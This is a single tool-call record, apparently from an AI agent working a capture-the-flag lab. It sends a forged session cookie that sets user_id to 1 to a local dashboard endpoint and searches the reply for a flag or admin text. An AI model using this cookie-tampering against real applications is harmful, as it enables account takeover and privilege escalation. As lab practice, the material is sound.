# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 篡改Session Cookie中的user_id为1并访问Dashboard","directly_call_identifier":"tamper_session_cookie_user_id","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahez1Q.UhmUbH2PZQpfv5slN3DRIsK-RV4","keyword":"flag","method":"GET","redirect-times":3,"regexp-match":"(flag\\{|CTF|admin|Welcome|error|Jane|Alice|Bob|root)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32783/dashboard"},"next_movements":[{"id":"session_dashboard_analysis","op":"doing"}]}
```

